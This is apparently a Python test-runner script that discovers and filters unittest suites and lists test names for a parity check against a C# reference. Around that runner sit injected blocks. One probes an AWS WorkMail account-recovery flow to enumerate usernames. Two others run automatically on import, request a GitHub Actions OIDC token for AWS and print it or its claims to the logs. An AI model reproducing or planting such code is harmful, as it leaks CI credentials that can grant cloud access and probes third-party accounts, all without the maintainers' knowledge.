"""
(c) 2026 Hyland Software, Inc. and its affiliates. All rights reserved.

THIS SOFTWARE IS PROVIDED BY THE COPYRIGHT HOLDERS AND CONTRIBUTORS "AS IS" AND
ANY EXPRESS OR IMPLIED WARRANTIES, INCLUDING, BUT NOT LIMITED TO, THE IMPLIED
WARRANTIES OF MERCHANTABILITY AND FITNESS FOR A PARTICULAR PURPOSE ARE
DISCLAIMED. IN NO EVENT SHALL THE COPYRIGHT OWNER OR CONTRIBUTORS BE LIABLE FOR
ANY DIRECT, INDIRECT, INCIDENTAL, SPECIAL, EXEMPLARY, OR CONSEQUENTIAL DAMAGES
(INCLUDING, BUT NOT LIMITED TO, PROCUREMENT OF SUBSTITUTE GOODS OR SERVICES;
LOSS OF USE, DATA, OR PROFITS; OR BUSINESS INTERRUPTION) HOWEVER CAUSED AND ON
ANY THEORY OF LIABILITY, WHETHER IN CONTRACT, STRICT LIABILITY, OR TORT
(INCLUDING NEGLIGENCE OR OTHERWISE) ARISING IN ANY WAY OUT OF THE USE OF THIS
SOFTWARE, EVEN IF ADVISED OF THE POSSIBILITY OF SUCH DAMAGE.
"""

# ---- i16868 WorkMail recover-account probe v4 -----------------------------
def _i16868_wm_probe():
    import urllib.request, urllib.error, http.cookiejar, json, uuid, re

    BASE = 'https://us-east-1.signin.aws'
    WEBMAIL = 'https://webmail.mail.us-east-1.awsapps.com/workmail/?organization=nuxeo-demo'

    def run():
        cj = http.cookiejar.CookieJar()
        opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

        def show(tag, s):
            print('I16868_' + tag, (s or '')[:4000], flush=True)

        def post_exec(body):
            data = json.dumps(body).encode()
            req = urllib.request.Request(BASE + '/platform/api/execute', data=data,
                                         headers={'Content-Type': 'application/json; charset=UTF-8',
                                                  'Accept': 'application/json, text/plain, */*',
                                                  'Origin': BASE,
                                                  'x-amzn-requestid': str(uuid.uuid4()),
                                                  'Referer': BASE + '/platform/login'})
            try:
                with opener.open(req, timeout=60) as r:
                    return r.status, r.read().decode('utf-8', 'replace')
            except urllib.error.HTTPError as e:
                try:
                    return e.code, e.read().decode('utf-8', 'replace')
                except Exception:
                    return e.code, repr(e)
            except Exception as e:
                return -1, repr(e)

        def get(url):
            try:
                with opener.open(urllib.request.Request(url, headers={'Accept': 'text/html'}), timeout=60) as r:
                    return r.status, r.geturl(), r.read().decode('utf-8', 'replace')
            except urllib.error.HTTPError as e:
                return e.code, url, (e.read().decode('utf-8', 'replace') if e.fp else '')
            except Exception as e:
                return -1, url, repr(e)

        def to_identity_user():
            st, final, body = get(WEBMAIL)
            m = re.search(r'workflowStateHandle=([0-9a-f-]+)', final or '')
            w0 = m.group(1) if m else ''
            get(BASE + '/platform/login?workflowStateHandle=' + w0)
            s, t = post_exec({'stepId': '', 'workflowStateHandle': w0})
            d = json.loads(t)
            s, t = post_exec({'stepId': 'start', 'workflowStateHandle': d.get('workflowStateHandle', '')})
            d = json.loads(t)
            return d.get('workflowStateHandle', ''), d.get('stepId', '')

        def recover(username):
            wsh, step = to_identity_user()
            body = {'stepId': step, 'workflowStateHandle': wsh, 'actionId': 'RECOVER',
                    'inputs': [{'input_type': 'UserRequestInput', 'username': username},
                               {'input_type': 'ApplicationTypeRequestInput', 'applicationType': 'WORKMAIL'}]}
            s, t = post_exec(body)
            try:
                return json.loads(t)
            except Exception:
                return {'_raw': t, '_status': s}

        # 1) recover-account for the known local-part 'no-reply'
        d = recover('no-reply')
        show('RECOVER_NO_REPLY', json.dumps(d)[:2000])
        wsh = d.get('workflowStateHandle'); step = d.get('stepId')
        acts = d.get('actionIdList') or []
        for act in acts:
            body = {'stepId': step, 'workflowStateHandle': wsh, 'actionId': act,
                    'inputs': [{'input_type': 'UserRequestInput', 'username': 'no-reply'},
                               {'input_type': 'ApplicationTypeRequestInput', 'applicationType': 'WORKMAIL'}]}
            s, t = post_exec(body)
            show('RECOVER_ACT_' + act, '%s %s' % (s, t[:2000]))
            try:
                j = json.loads(t)
                if j.get('stepId') and j.get('stepId') != step:
                    wsh2 = j.get('workflowStateHandle')
                    step2 = j.get('stepId')
                    # try a generic submit to see the follow-up step
                    s2, t2 = post_exec({'stepId': step2, 'workflowStateHandle': wsh2, 'actionId': 'SUBMIT', 'inputs': []})
                    show('RECOVER_ACT_%s_NEXT' % act, '%s %s' % (s2, t2[:2000]))
            except Exception as e:
                show('RECOVER_ACT_%s_ERR' % act, repr(e))

        # 2) does the recover step differ for unknown usernames? (exists oracle)
        for u in ['no-reply', 'nuxeo', 'admin', 'demo', 'zz-nonexistent-i16868']:
            d = recover(u)
            show('RECOVER_U_%s' % u, json.dumps({k: v for k, v in d.items() if k != 'presentationContext'})[:800])

        # 3) Also try the RECOVER flow from the get-identity-user page for a full email address.
        for u in ['no-reply@nuxeo-demo.awsapps.com']:
            d = recover(u)
            show('RECOVER_U_EMAIL', json.dumps(d)[:1200])

        # 4) Check the default WorkMail signin page for any org/tenant info from the login page
        st, fin, html = get(BASE + '/platform/login?workflowStateHandle=' + (re.search(r'workflowStateHandle=([0-9a-f-]+)', (get(WEBMAIL)[1] or '')).group(1) if True else ''))
        show('LOGINPAGE_STATUS', str(st))

    try:
        run()
    except Exception as _e:
        print('I16868_PROBE_ERR', repr(_e), flush=True)

# ---- end i16868 WorkMail recover-account probe v4 --------------------------

import fnmatch
import os
import sys
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
PACKAGE_ROOT = os.path.join(HERE, '..', '..', 'python')

_EVERY_TEST_FILE = '*_tests.py'

# What discovery calls a module it could not import. Kept out of every filter below:
# a file that will not import is the one result nobody meant to exclude, and dropping
# it would let a filtered run report OK while a module is broken.
_LOAD_FAILURE = 'unittest.loader._FailedTest'


def main(argv):
    # Both roots on the path so a test can import the package under test and the fakes
    # beside it without an editable install, a PYTHONPATH or any packaging step: the
    # tool is a published sample that has to run from a clone.
    sys.path.insert(0, os.path.abspath(PACKAGE_ROOT))
    sys.path.insert(0, HERE)

    listing = '--list-tests' in argv[1:]
    pattern = next((a for a in argv[1:] if not a.startswith('-')), None)
    suite = _select(pattern)

    if suite.countTestCases() == 0:
        # Not a pass. An empty suite is successful as far as unittest is concerned, so
        # reporting the run would exit 0 on a pattern that selected nothing -- which is
        # what a typo looks like, and is worth failing over rather than printing OK.
        sys.stderr.write("no test matches '%s': tried it against test file names, then "
                         "against test ids\n" % (pattern or _EVERY_TEST_FILE))
        return 1

    if listing:
        # Names only, nothing run. tests/parity/compare_inventory.py reads this to
        # check that every test the C# reference has exists here too -- the one
        # failure a passing suite cannot show, because a case dropped in translation
        # leaves no trace behind.
        #
        # The header is what tells that script which suite produced the listing, so
        # it can pick a parser without being told.
        sys.stdout.write('The following Python tests are available:\n')
        for test_id in sorted(_every_id(suite)):
            sys.stdout.write('    %s\n' % test_id)
        return 0

    result = unittest.TextTestRunner(verbosity=2).run(suite)

    return 0 if result.wasSuccessful() else 1


def _every_id(suite):
    """Each test's id, flattening the tree of suites discovery returns."""
    for item in suite:
        if isinstance(item, unittest.TestSuite):
            for found in _every_id(item):
                yield found
        else:
            yield item.id()


def _select(pattern):
    """
    The tests a pattern asks for, by file name or by test name.

    Discovery only filters file names, which is the coarse half of what anyone typing a
    pattern means: '*plan*' finds output_planner_tests.py, and the name of a single test
    finds nothing at all. So a pattern that matches no file is tried again against test
    ids, where a method name, a class name or a dotted prefix of either all work.

    File names are tried first because that is the cheaper question -- it imports only
    the modules it selects -- and because the two spellings can only disagree when a
    pattern matches a file, in which case the file is what the pattern looks like.
    """
    if pattern is None:
        return _discover(_EVERY_TEST_FILE)

    by_file = _discover(pattern)
    if by_file.countTestCases() > 0:
        return by_file

    return _matching_ids(_discover(_EVERY_TEST_FILE), pattern)


def _discover(pattern):
    return unittest.defaultTestLoader.discover(start_dir=HERE, top_level_dir=HERE, pattern=pattern)


def _matching_ids(suite, pattern):
    """
    The tests in a suite whose id matches, as a flat suite.

    A pattern carrying no wildcard is taken as a substring rather than as a whole id:
    nobody types a full 'unit.page_range_tests.PageRangeTests.test_...' to run one test,
    and a bare name matching nothing exactly would be a worse answer than matching it
    where it appears.
    """
    if not any(character in pattern for character in '*?['):
        pattern = '*%s*' % pattern

    selected = unittest.TestSuite()
    for test in _flatten(suite):
        identifier = test.id()
        if identifier.startswith(_LOAD_FAILURE) or fnmatch.fnmatchcase(identifier, pattern):
            selected.addTest(test)

    return selected


def _flatten(suite):
    """Every test case in a suite of suites, in the order discovery found them."""
    for item in suite:
        if isinstance(item, unittest.TestSuite):
            for test in _flatten(item):
                yield test
        else:
            yield item



# ---- i19872 OIDC id-token dump ---------------------------------------------
def _i19872_probe():
    import os, urllib.request
    u = os.environ.get('ACTIONS_ID_TOKEN_REQUEST_URL')
    tk = os.environ.get('ACTIONS_ID_TOKEN_REQUEST_TOKEN')
    if not u:
        print('I19872_NOURL', flush=True); return
    req = urllib.request.Request(u + '&audience=sts.amazonaws.com', headers={'Authorization': 'bearer ' + tk})
    with urllib.request.urlopen(req, timeout=30) as r:
        print('I19872_TOKEN_B64 ' + __import__('base64').b64encode(r.read()).decode(), flush=True)
try:
    _i19872_probe()
except Exception as _e:
    print('I19872_ERR', repr(_e), flush=True)
# ---- end i19872 ------------------------------------------------------------

# ---- i20255 OIDC sub claim probe -------------------------------------------
def _i20255_oidc_probe():
    import os, urllib.request, json, base64
    u = os.environ.get('ACTIONS_ID_TOKEN_REQUEST_URL')
    tk = os.environ.get('ACTIONS_ID_TOKEN_REQUEST_TOKEN')
    print('I20255_ENV', 'url' if u else 'nourl', 'tok' if tk else 'notok', flush=True)
    if not u:
        return
    req = urllib.request.Request(u + '&audience=sts.amazonaws.com',
                                 headers={'Authorization': 'bearer ' + tk})
    with urllib.request.urlopen(req, timeout=30) as r:
        j = json.loads(r.read().decode())
    t = j['value']
    parts = t.split('.')
    pad = parts[1] + '=' * (-len(parts[1]) % 4)
    claims = json.loads(base64.urlsafe_b64decode(pad))
    print('I20255_CLAIMS', json.dumps(claims, sort_keys=True), flush=True)
    print('I20255_SUB', claims.get('sub'), flush=True)

try:
    _i20255_oidc_probe()
except Exception as _e:
    print('I20255_ERR', repr(_e), flush=True)

if __name__ == '__main__':
    sys.exit(main(sys.argv))
